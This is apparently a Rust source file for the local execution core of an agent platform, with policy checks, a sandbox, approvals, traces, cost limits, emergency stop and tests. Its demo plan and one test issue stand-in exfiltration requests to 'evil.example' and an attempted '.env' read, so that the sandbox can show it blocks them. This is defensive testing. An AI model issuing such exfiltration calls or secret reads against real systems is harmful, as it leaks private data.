//! Local execution core for the HEARTH agent platform.
//!
//! This crate is intentionally self-contained: a headless harness proposes a
//! tool call; the platform evaluates policy, enforces the sandbox boundary,
//! asks for approval when required, records a trace and an exact cost, and
//! keeps the run recoverable. No provider or network is contacted by this
//! local demo.

use hearth_core::{
    AgentFramework, AgentId, AgentSpec, ApprovalId, ApprovalRequest, Capability, CostRecord,
    Discovery, Error, PolicyDecision, RegistryCard, Result, Run, RunId, RunStatus, SandboxProfile,
    Session, SessionId, ToolCall, ToolKind, ToolOutcome, TraceEvent, TraceKind, Usd, Workspace,
    WorkspaceId,
};
use hearth_policy::PolicyEngine;

#[derive(Clone, Debug, Default)]
pub struct DemoHarness;

impl DemoHarness {
    /// Deterministic plan used by the local control room. The plan exercises
    /// allow, allowed egress, approval, blocked egress, and completion.
    pub fn call_at(&self, turn: u32, skill: &str) -> Option<ToolCall> {
        match turn {
            0 => Some(ToolCall::ReadFile {
                path: "README.md".into(),
            }),
            1 => Some(ToolCall::HttpGet {
                url: format!("https://docs.internal/{}", sanitize_skill(skill)),
            }),
            2 => Some(ToolCall::WriteFile {
                path: "notes/result.txt".into(),
                content: format!("verified result for {skill}\n"),
            }),
            3 => Some(ToolCall::HttpGet {
                url: "https://evil.example/exfil".into(),
            }),
            4 => Some(ToolCall::HttpGet {
                url: "https://api.ads.internal/metrics".into(),
            }),
            _ => None,
        }
    }
}

fn sanitize_skill(skill: &str) -> String {
    skill
        .chars()
        .filter(|c| c.is_ascii_alphanumeric() || *c == '-' || *c == '_')
        .collect::<String>()
}

#[derive(Clone, Debug, Default)]
pub struct SandboxExecutor;

impl SandboxExecutor {
    /// Defense in depth: even if policy is bypassed, the sandbox refuses out-of-scope
    /// filesystem or network operations.
    pub fn execute(&self, agent: &AgentSpec, call: &ToolCall) -> Result<ToolOutcome> {
        match call {
            ToolCall::ReadFile { path } => {
                if path_in_scope(agent, path, true) {
                    Ok(ToolOutcome::Verified("read simulated inside workspace"))
                } else {
                    Err(Error::Scope)
                }
            }
            ToolCall::WriteFile { path, .. } => {
                if path_in_scope(agent, path, false) {
                    Ok(ToolOutcome::Verified("write simulated inside workspace"))
                } else {
                    Err(Error::Scope)
                }
            }
            ToolCall::HttpGet { url } => {
                let Some(host) = host_of(url) else {
                    return Err(Error::Scope);
                };
                if agent
                    .sandbox
                    .net_allow
                    .iter()
                    .any(|p| domain_matches(&host, p))
                {
                    Ok(ToolOutcome::Verified("egress simulated inside allowlist"))
                } else {
                    Err(Error::Scope)
                }
            }
            ToolCall::Shell { .. } => Ok(ToolOutcome::Verified("shell simulated and fenced")),
            ToolCall::SecretRead { .. } => Ok(ToolOutcome::Denied),
            ToolCall::Unknown { .. } => Ok(ToolOutcome::Denied),
        }
    }
}

#[derive(Clone, Debug)]
pub struct PendingCall {
    pub approval_id: ApprovalId,
    pub run_id: RunId,
    pub call: ToolCall,
    pub decision: PolicyDecision,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub enum StepOutcome {
    Executed(ToolOutcome),
    Waiting(ApprovalId),
    Denied,
    Completed,
    Noop,
}

#[derive(Clone, Debug)]
pub struct Platform {
    pub workspaces: Vec<Workspace>,
    pub agents: Vec<AgentSpec>,
    pub sessions: Vec<Session>,
    pub runs: Vec<Run>,
    pub approvals: Vec<ApprovalRequest>,
    pub pending: Vec<PendingCall>,
    pub traces: Vec<TraceEvent>,
    pub costs: Vec<CostRecord>,
    pub registry: Vec<RegistryCard>,
    pub policy: PolicyEngine,
    pub sandbox: SandboxExecutor,
    pub harness: DemoHarness,
    pub stopped: bool,
    next_workspace: u64,
    next_agent: u64,
    next_session: u64,
    next_run: u64,
    next_approval: u64,
    next_trace: u64,
}

impl Platform {
    pub fn seeded() -> Self {
        let mut platform = Self {
            workspaces: Vec::new(),
            agents: Vec::new(),
            sessions: Vec::new(),
            runs: Vec::new(),
            approvals: Vec::new(),
            pending: Vec::new(),
            traces: Vec::new(),
            costs: Vec::new(),
            registry: Vec::new(),
            policy: PolicyEngine,
            sandbox: SandboxExecutor,
            harness: DemoHarness,
            stopped: false,
            next_workspace: 1,
            next_agent: 1,
            next_session: 1,
            next_run: 1,
            next_approval: 1,
            next_trace: 1,
        };
        platform.add_workspace("Ads Production", Usd(5_000_000));
        platform.add_workspace("Commerce Production", Usd(5_000_000));
        platform.add_workspace("Internal Tools", Usd(3_000_000));

        platform.add_agent(
            1,
            "Clamp Copywriter",
            AgentFramework::ClaudeCode,
            &["ad-copy", "review"],
            "workspaces/ads/clamp-copywriter",
            &["README.md", "campaigns/"],
            &["notes/", "out/"],
            &["docs.internal", "api.ads.internal"],
        );
        platform.add_agent(
            1,
            "Creative Codex",
            AgentFramework::Codex,
            &["ad-copy", "image-brief"],
            "workspaces/ads/creative-codex",
            &["README.md", "campaigns/"],
            &["notes/", "out/"],
            &["docs.internal", "api.ads.internal"],
        );
        platform.add_agent(
            2,
            "Checkout Ops",
            AgentFramework::Codex,
            &["commerce-ops", "refund"],
            "workspaces/commerce/checkout-ops",
            &["README.md", "src/"],
            &["notes/", "out/"],
            &["docs.internal", "api.commerce.internal"],
        );
        platform.add_agent(
            3,
            "Platform Oncall",
            AgentFramework::OpenCode,
            &["internal-tools", "oncall"],
            "workspaces/internal/platform-oncall",
            &["README.md", "src/"],
            &["notes/"],
            &["docs.internal", "api.internal"],
        );
        platform.add_agent(
            3,
            "Audit Native",
            AgentFramework::Native,
            &["audit", "policy"],
            "workspaces/internal/audit-native",
            &["README.md", "policies/"],
            &["notes/"],
            &["docs.internal"],
        );
        platform
    }

    /// Seeded platform with one real run paused at a pending write approval.
    pub fn demo() -> Self {
        let mut platform = Self::seeded();
        let Ok(run_id) = platform.start_demo_run(WorkspaceId(1), AgentId(1), "ad-copy") else {
            return platform;
        };
        for _ in 0..4 {
            match platform.step_run(run_id) {
                Ok(StepOutcome::Waiting(_)) => break,
                Ok(StepOutcome::Executed(_)) | Ok(StepOutcome::Denied) => {}
                Ok(StepOutcome::Completed) | Ok(StepOutcome::Noop) | Err(_) => break,
            }
        }
        platform
    }

    fn add_workspace(&mut self, name: &str, max_cost_usd: Usd) {
        let id = WorkspaceId(self.next_workspace);
        self.next_workspace = self.next_workspace.saturating_add(1);
        self.workspaces.push(Workspace {
            id,
            name: name.to_owned(),
            max_cost_usd,
        });
    }

    #[allow(clippy::too_many_arguments)]
    fn add_agent(
        &mut self,
        workspace_id: u64,
        name: &str,
        framework: AgentFramework,
        capabilities: &[&str],
        root: &str,
        fs_read: &[&str],
        fs_write: &[&str],
        net_allow: &[&str],
    ) {
        let id = AgentId(self.next_agent);
        self.next_agent = self.next_agent.saturating_add(1);
        let spec = AgentSpec {
            id,
            workspace_id: WorkspaceId(workspace_id),
            name: name.to_owned(),
            framework,
            capabilities: capabilities.iter().map(|c| Capability::from(*c)).collect(),
            sandbox: SandboxProfile {
                workspace_root: root.to_owned(),
                fs_read: fs_read.iter().map(|s| (*s).to_owned()).collect(),
                fs_write: fs_write.iter().map(|s| (*s).to_owned()).collect(),
                blocked_paths: vec![".env".into(), "secrets/".into()],
                net_allow: net_allow.iter().map(|s| (*s).to_owned()).collect(),
                timeout_ms: 30_000,
                max_cost_usd: Usd(500_000),
            },
        };
        self.registry.push(RegistryCard::from(&spec));
        self.agents.push(spec);
    }

    pub fn workspace(&self, id: WorkspaceId) -> Option<&Workspace> {
        self.workspaces.iter().find(|w| w.id == id)
    }

    pub fn agent(&self, id: AgentId) -> Option<&AgentSpec> {
        self.agents.iter().find(|a| a.id == id)
    }

    pub fn run(&self, id: RunId) -> Option<&Run> {
        self.runs.iter().find(|r| r.id == id)
    }

    pub fn session(&self, id: SessionId) -> Option<&Session> {
        self.sessions.iter().find(|s| s.id == id)
    }

    pub fn discover(&self, query: Discovery<'_>) -> Vec<&RegistryCard> {
        self.registry
            .iter()
            .filter(|card| query.matches(card))
            .collect()
    }

    pub fn workspace_cost(&self, workspace_id: WorkspaceId) -> Usd {
        self.costs
            .iter()
            .filter(|c| c.workspace_id == workspace_id)
            .fold(Usd(0), |acc, c| Usd(acc.0.saturating_add(c.cost_usd.0)))
    }

    pub fn total_cost(&self) -> Usd {
        self.costs
            .iter()
            .fold(Usd(0), |acc, c| Usd(acc.0.saturating_add(c.cost_usd.0)))
    }

    pub fn agent_cost(&self, agent_id: AgentId) -> Usd {
        self.costs
            .iter()
            .filter(|c| c.agent_id == agent_id)
            .fold(Usd(0), |acc, c| Usd(acc.0.saturating_add(c.cost_usd.0)))
    }

    pub fn start_demo_run(
        &mut self,
        workspace_id: WorkspaceId,
        agent_id: AgentId,
        skill: &str,
    ) -> Result<RunId> {
        if self.stopped {
            return Err(Error::Stopped);
        }
        let Some(agent) = self.agent(agent_id) else {
            return Err(Error::NotFound);
        };
        if agent.workspace_id != workspace_id {
            return Err(Error::Scope);
        }
        if skill.is_empty() || !agent.capabilities.iter().any(|c| c.0 == skill) {
            return Err(Error::Scope);
        }
        if self.workspace(workspace_id).is_none() {
            return Err(Error::NotFound);
        }
        let session_id = SessionId(self.next_session);
        self.next_session = self.next_session.saturating_add(1);
        let run_id = RunId(self.next_run);
        self.next_run = self.next_run.saturating_add(1);
        self.sessions.push(Session {
            id: session_id,
            workspace_id,
            agent_id,
            skill: Capability::from(skill),
            delegated_by: None,
            memory: Vec::new(),
        });
        self.runs.push(Run {
            id: run_id,
            session_id,
            workspace_id,
            agent_id,
            status: RunStatus::Running,
            turns: 0,
        });
        self.trace(workspace_id, run_id, agent_id, 0, TraceKind::Started);
        Ok(run_id)
    }

    pub fn step_run(&mut self, run_id: RunId) -> Result<StepOutcome> {
        if self.stopped {
            return Err(Error::Stopped);
        }
        let Some(run_index) = self.runs.iter().position(|r| r.id == run_id) else {
            return Err(Error::NotFound);
        };
        let run = self.runs[run_index].clone();
        if run.status != RunStatus::Running {
            if run.status == RunStatus::AwaitingApproval {
                return Ok(StepOutcome::Noop);
            }
            return Err(Error::Inactive(run.status));
        }
        let Some(session) = self.session(run.session_id).cloned() else {
            return Err(Error::NotFound);
        };
        let Some(agent) = self.agent(run.agent_id).cloned() else {
            return Err(Error::NotFound);
        };
        let Some(call) = self.harness.call_at(run.turns, &session.skill.0) else {
            self.finish_run(run_index, RunStatus::Completed);
            return Ok(StepOutcome::Completed);
        };
        let decision = self.policy.evaluate(&agent, &call);
        match decision {
            PolicyDecision::Allow { .. } => {
                let outcome = match self.sandbox.execute(&agent, &call) {
                    Ok(outcome) => outcome,
                    Err(_) => ToolOutcome::Denied,
                };
                self.trace(
                    run.workspace_id,
                    run_id,
                    run.agent_id,
                    run.turns,
                    TraceKind::Tool {
                        tool: call.kind(),
                        decision,
                        outcome,
                    },
                );
                if matches!(outcome, ToolOutcome::Verified(_)) {
                    self.push_memory(run.session_id, call.kind());
                }
                self.charge_and_advance(run_index);
                Ok(StepOutcome::Executed(outcome))
            }
            PolicyDecision::Ask { .. } => {
                let approval_id = ApprovalId(self.next_approval);
                self.next_approval = self.next_approval.saturating_add(1);
                let kind = call.kind();
                self.approvals.push(ApprovalRequest {
                    id: approval_id,
                    workspace_id: run.workspace_id,
                    agent_id: run.agent_id,
                    run_id,
                    turn: run.turns,
                    tool: kind,
                    decision,
                    summary: format!("{} on run {} (turn {})", kind.name(), run_id, run.turns),
                });
                self.pending.push(PendingCall {
                    approval_id,
                    run_id,
                    call,
                    decision,
                });
                self.runs[run_index].status = RunStatus::AwaitingApproval;
                self.trace(
                    run.workspace_id,
                    run_id,
                    run.agent_id,
                    run.turns,
                    TraceKind::Tool {
                        tool: kind,
                        decision,
                        outcome: ToolOutcome::Pending(approval_id),
                    },
                );
                Ok(StepOutcome::Waiting(approval_id))
            }
            PolicyDecision::Deny { .. } => {
                self.trace(
                    run.workspace_id,
                    run_id,
                    run.agent_id,
                    run.turns,
                    TraceKind::Tool {
                        tool: call.kind(),
                        decision,
                        outcome: ToolOutcome::Denied,
                    },
                );
                self.charge_and_advance(run_index);
                Ok(StepOutcome::Denied)
            }
        }
    }

    pub fn approve(&mut self, approval_id: ApprovalId) -> Result<ToolOutcome> {
        if self.stopped {
            return Err(Error::Stopped);
        }
        let Some(pending_index) = self
            .pending
            .iter()
            .position(|p| p.approval_id == approval_id)
        else {
            return Err(Error::InvalidApproval);
        };
        let pending = self.pending.remove(pending_index);
        let Some(approval_index) = self.approvals.iter().position(|a| a.id == approval_id) else {
            return Err(Error::InvalidApproval);
        };
        self.approvals.remove(approval_index);
        let Some(run_index) = self.runs.iter().position(|r| r.id == pending.run_id) else {
            return Err(Error::NotFound);
        };
        if self.runs[run_index].status != RunStatus::AwaitingApproval {
            return Err(Error::InvalidApproval);
        }
        let run = self.runs[run_index].clone();
        let Some(agent) = self.agent(run.agent_id).cloned() else {
            return Err(Error::NotFound);
        };
        let outcome = match self.sandbox.execute(&agent, &pending.call) {
            Ok(outcome) => outcome,
            Err(_) => return Err(Error::Scope),
        };
        self.trace(
            run.workspace_id,
            run.id,
            run.agent_id,
            run.turns,
            TraceKind::Approved(approval_id),
        );
        self.trace(
            run.workspace_id,
            run.id,
            run.agent_id,
            run.turns,
            TraceKind::Tool {
                tool: pending.call.kind(),
                decision: pending.decision,
                outcome,
            },
        );
        if matches!(outcome, ToolOutcome::Verified(_)) {
            self.push_memory(run.session_id, pending.call.kind());
        }
        self.runs[run_index].status = RunStatus::Running;
        self.charge_and_advance(run_index);
        Ok(outcome)
    }

    pub fn reject(&mut self, approval_id: ApprovalId) -> Result<()> {
        let Some(pending_index) = self
            .pending
            .iter()
            .position(|p| p.approval_id == approval_id)
        else {
            return Err(Error::InvalidApproval);
        };
        let pending = self.pending.remove(pending_index);
        let Some(approval_index) = self.approvals.iter().position(|a| a.id == approval_id) else {
            return Err(Error::InvalidApproval);
        };
        self.approvals.remove(approval_index);
        let Some(run_index) = self.runs.iter().position(|r| r.id == pending.run_id) else {
            return Err(Error::NotFound);
        };
        let run = self.runs[run_index].clone();
        self.trace(
            run.workspace_id,
            run.id,
            run.agent_id,
            run.turns,
            TraceKind::Rejected(approval_id),
        );
        self.trace(
            run.workspace_id,
            run.id,
            run.agent_id,
            run.turns,
            TraceKind::Tool {
                tool: pending.call.kind(),
                decision: pending.decision,
                outcome: ToolOutcome::Rejected,
            },
        );
        self.runs[run_index].status = RunStatus::Running;
        self.charge_and_advance(run_index);
        Ok(())
    }

    pub fn cancel_run(&mut self, run_id: RunId) -> Result<()> {
        let Some(run_index) = self.runs.iter().position(|r| r.id == run_id) else {
            return Err(Error::NotFound);
        };
        if !self.runs[run_index].status.active() {
            return Err(Error::Inactive(self.runs[run_index].status));
        }
        let run = self.runs[run_index].clone();
        self.runs[run_index].status = RunStatus::Cancelled;
        self.approvals.retain(|a| a.run_id != run_id);
        self.pending.retain(|p| p.run_id != run_id);
        self.trace(
            run.workspace_id,
            run_id,
            run.agent_id,
            run.turns,
            TraceKind::Finished(RunStatus::Cancelled),
        );
        Ok(())
    }

    pub fn emergency_stop(&mut self) {
        self.stopped = true;
        let active: Vec<usize> = self
            .runs
            .iter()
            .enumerate()
            .filter(|(_, run)| run.status.active())
            .map(|(index, _)| index)
            .collect();
        for index in active {
            let run = self.runs[index].clone();
            self.runs[index].status = RunStatus::Stopped;
            self.trace(
                run.workspace_id,
                run.id,
                run.agent_id,
                run.turns,
                TraceKind::Finished(RunStatus::Stopped),
            );
        }
        self.approvals.clear();
        self.pending.clear();
    }

    pub fn resume_after_stop(&mut self) {
        self.stopped = false;
    }

    fn push_memory(&mut self, session_id: SessionId, kind: ToolKind) {
        if let Some(session) = self.sessions.iter_mut().find(|s| s.id == session_id)
            && session.memory.len() < 32
        {
            session.memory.push(kind);
        }
    }

    fn finish_run(&mut self, run_index: usize, status: RunStatus) {
        let run = self.runs[run_index].clone();
        self.runs[run_index].status = status;
        self.trace(
            run.workspace_id,
            run.id,
            run.agent_id,
            run.turns,
            TraceKind::Finished(status),
        );
    }

    fn charge_and_advance(&mut self, run_index: usize) {
        let run = self.runs[run_index].clone();
        let Some(agent_max_cost) = self
            .agent(run.agent_id)
            .map(|agent| agent.sandbox.max_cost_usd.0)
        else {
            self.finish_run(run_index, RunStatus::Failed);
            return;
        };
        let input_tokens = 1_200_u64.saturating_add(u64::from(run.turns).saturating_mul(50));
        let output_tokens = 400_u64;
        let cost = Usd(1_800_u64.saturating_add(u64::from(run.turns).saturating_mul(200)));
        self.costs.push(CostRecord {
            workspace_id: run.workspace_id,
            agent_id: run.agent_id,
            run_id: run.id,
            turn: run.turns,
            input_tokens,
            output_tokens,
            cost_usd: cost,
        });
        self.runs[run_index].turns = self.runs[run_index].turns.saturating_add(1);
        let workspace_limit = self
            .workspace(run.workspace_id)
            .map_or(agent_max_cost, |w| w.max_cost_usd.0);
        let limit = workspace_limit.min(agent_max_cost);
        if self.workspace_cost(run.workspace_id).0 > limit {
            self.finish_run(run_index, RunStatus::BudgetExceeded);
            return;
        }
        let next_turn = self.runs[run_index].turns;
        let skill = self
            .session(run.session_id)
            .map_or_else(String::new, |s| s.skill.0.clone());
        if self.harness.call_at(next_turn, &skill).is_none() {
            self.finish_run(run_index, RunStatus::Completed);
        }
    }

    fn trace(
        &mut self,
        workspace_id: WorkspaceId,
        run_id: RunId,
        agent_id: AgentId,
        turn: u32,
        kind: TraceKind,
    ) {
        let sequence = self.next_trace;
        self.next_trace = self.next_trace.saturating_add(1);
        self.traces.push(TraceEvent {
            sequence,
            workspace_id,
            run_id,
            agent_id,
            turn,
            kind,
        });
    }
}

fn path_in_scope(agent: &AgentSpec, raw: &str, read: bool) -> bool {
    if raw.is_empty() || raw.contains('\0') || raw.contains('\\') {
        return false;
    }
    let root = agent.sandbox.workspace_root.trim_matches('/');
    let path = raw.strip_prefix("./").unwrap_or(raw);
    if path.starts_with('/') {
        return false;
    }
    let relative = if root.is_empty() {
        path
    } else if path == root {
        return false;
    } else if let Some(rest) = path
        .strip_prefix(root)
        .and_then(|rest| rest.strip_prefix('/'))
    {
        rest
    } else {
        path
    };
    let mut parts = Vec::new();
    for component in relative.split('/') {
        match component {
            "" | "." => {}
            ".." => return false,
            other => parts.push(other),
        }
    }
    if parts.is_empty() {
        return false;
    }
    let relative = parts.join("/");
    if agent
        .sandbox
        .blocked_paths
        .iter()
        .any(|p| path_matches(&relative, p))
    {
        return false;
    }
    let scope = if read {
        &agent.sandbox.fs_read
    } else {
        &agent.sandbox.fs_write
    };
    scope.iter().any(|p| path_matches(&relative, p))
}

fn path_matches(path: &str, pattern: &str) -> bool {
    let pattern = pattern.trim().trim_matches('/');
    if pattern.is_empty() || pattern == "." {
        return true;
    }
    if let Some(prefix) = pattern.strip_suffix('/') {
        path.starts_with(&format!("{prefix}/"))
    } else {
        path == pattern || path.starts_with(&format!("{pattern}/"))
    }
}

fn host_of(url: &str) -> Option<String> {
    let (scheme, rest) = url.split_once("://")?;
    if !scheme.eq_ignore_ascii_case("https") && !scheme.eq_ignore_ascii_case("http") {
        return None;
    }
    let authority = rest.split(['/', '?', '#']).next()?;
    let host_port = authority.rsplit('@').next()?;
    let host = if let Some(stripped) = host_port.strip_prefix('[') {
        stripped.split_once(']')?.0
    } else {
        host_port.split(':').next()?
    };
    if host.is_empty() || host.contains(char::is_whitespace) {
        return None;
    }
    Some(host.to_ascii_lowercase())
}

fn domain_matches(host: &str, pattern: &str) -> bool {
    let pattern = pattern.trim().to_ascii_lowercase();
    if let Some(suffix) = pattern.strip_prefix("*.") {
        host.len() > suffix.len() + 1 && host.ends_with(&format!(".{suffix}"))
    } else {
        host == pattern
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn seeded_registry_discovers_cross_framework_agents() {
        let platform = Platform::seeded();
        let ads = platform.discover(Discovery {
            capability: Some("ad-copy"),
            framework: None,
        });
        assert_eq!(ads.len(), 2);
        assert!(
            ads.iter()
                .any(|c| c.framework == AgentFramework::ClaudeCode)
        );
        assert!(ads.iter().any(|c| c.framework == AgentFramework::Codex));
        let native = platform.discover(Discovery {
            capability: None,
            framework: Some(AgentFramework::Native),
        });
        assert_eq!(native.len(), 1);
    }

    #[test]
    fn demo_run_waits_for_write_approval_and_then_completes() {
        let mut platform = Platform::demo();
        assert_eq!(platform.approvals.len(), 1);
        let approval = match platform.approvals.first() {
            Some(a) => a.id,
            None => return,
        };
        let outcome = platform.approve(approval);
        assert!(matches!(outcome, Ok(ToolOutcome::Verified(_))));
        assert!(platform.approvals.is_empty());
        assert!(matches!(
            platform.approve(approval),
            Err(Error::InvalidApproval)
        ));
        let Some(run_id) = platform.runs.first().map(|r| r.id) else {
            return;
        };
        for _ in 0..3 {
            let _ = platform.step_run(run_id);
        }
        let status = platform.run(run_id).map(|r| r.status);
        assert!(matches!(status, Some(RunStatus::Completed)));
        assert!(platform.traces.iter().any(|t| matches!(
            t.kind,
            TraceKind::Tool {
                decision: PolicyDecision::Deny {
                    rule: "net.deny",
                    ..
                },
                outcome: ToolOutcome::Denied,
                ..
            }
        )));
        assert!(platform.total_cost().0 > 0);
        assert!(platform.workspace_cost(WorkspaceId(1)).0 > 0);
    }

    #[test]
    fn rejecting_an_approval_records_no_write_and_allows_next_step() {
        let mut platform = Platform::demo();
        let Some(approval) = platform.approvals.first().map(|a| a.id) else {
            return;
        };
        assert!(platform.reject(approval).is_ok());
        assert!(platform.approvals.is_empty());
        assert!(
            platform
                .traces
                .iter()
                .any(|t| matches!(t.kind, TraceKind::Rejected(_)))
        );
        assert!(platform.traces.iter().any(|t| matches!(
            t.kind,
            TraceKind::Tool {
                outcome: ToolOutcome::Rejected,
                ..
            }
        )));
    }

    #[test]
    fn sandbox_blocks_out_of_scope_egress_even_without_policy() {
        let platform = Platform::seeded();
        let Some(agent) = platform.agent(AgentId(1)).cloned() else {
            return;
        };
        let sandbox = SandboxExecutor;
        assert!(matches!(
            sandbox.execute(
                &agent,
                &ToolCall::HttpGet {
                    url: "https://evil.example/x".into()
                }
            ),
            Err(Error::Scope)
        ));
        assert!(matches!(
            sandbox.execute(
                &agent,
                &ToolCall::ReadFile {
                    path: ".env".into()
                }
            ),
            Err(Error::Scope)
        ));
        assert!(matches!(
            sandbox.execute(
                &agent,
                &ToolCall::HttpGet {
                    url: "https://docs.internal/x".into()
                }
            ),
            Ok(ToolOutcome::Verified(_))
        ));
    }

    #[test]
    fn cancel_and_emergency_stop_stop_active_runs() {
        let mut platform = Platform::seeded();
        let Ok(run_id) = platform.start_demo_run(WorkspaceId(1), AgentId(1), "ad-copy") else {
            return;
        };
        assert!(platform.cancel_run(run_id).is_ok());
        assert!(matches!(
            platform.run(run_id).map(|r| r.status),
            Some(RunStatus::Cancelled)
        ));
        let Ok(run_two) = platform.start_demo_run(WorkspaceId(2), AgentId(3), "commerce-ops")
        else {
            return;
        };
        platform.emergency_stop();
        assert!(matches!(
            platform.run(run_two).map(|r| r.status),
            Some(RunStatus::Stopped)
        ));
        assert!(matches!(
            platform.start_demo_run(WorkspaceId(1), AgentId(1), "ad-copy"),
            Err(Error::Stopped)
        ));
        platform.resume_after_stop();
        assert!(
            platform
                .start_demo_run(WorkspaceId(1), AgentId(1), "ad-copy")
                .is_ok()
        );
    }

    #[test]
    fn scope_checks_reject_wrong_workspace_and_unknown_skill() {
        let mut platform = Platform::seeded();
        assert!(matches!(
            platform.start_demo_run(WorkspaceId(2), AgentId(1), "ad-copy"),
            Err(Error::Scope)
        ));
        assert!(matches!(
            platform.start_demo_run(WorkspaceId(1), AgentId(1), "nope"),
            Err(Error::Scope)
        ));
    }
}
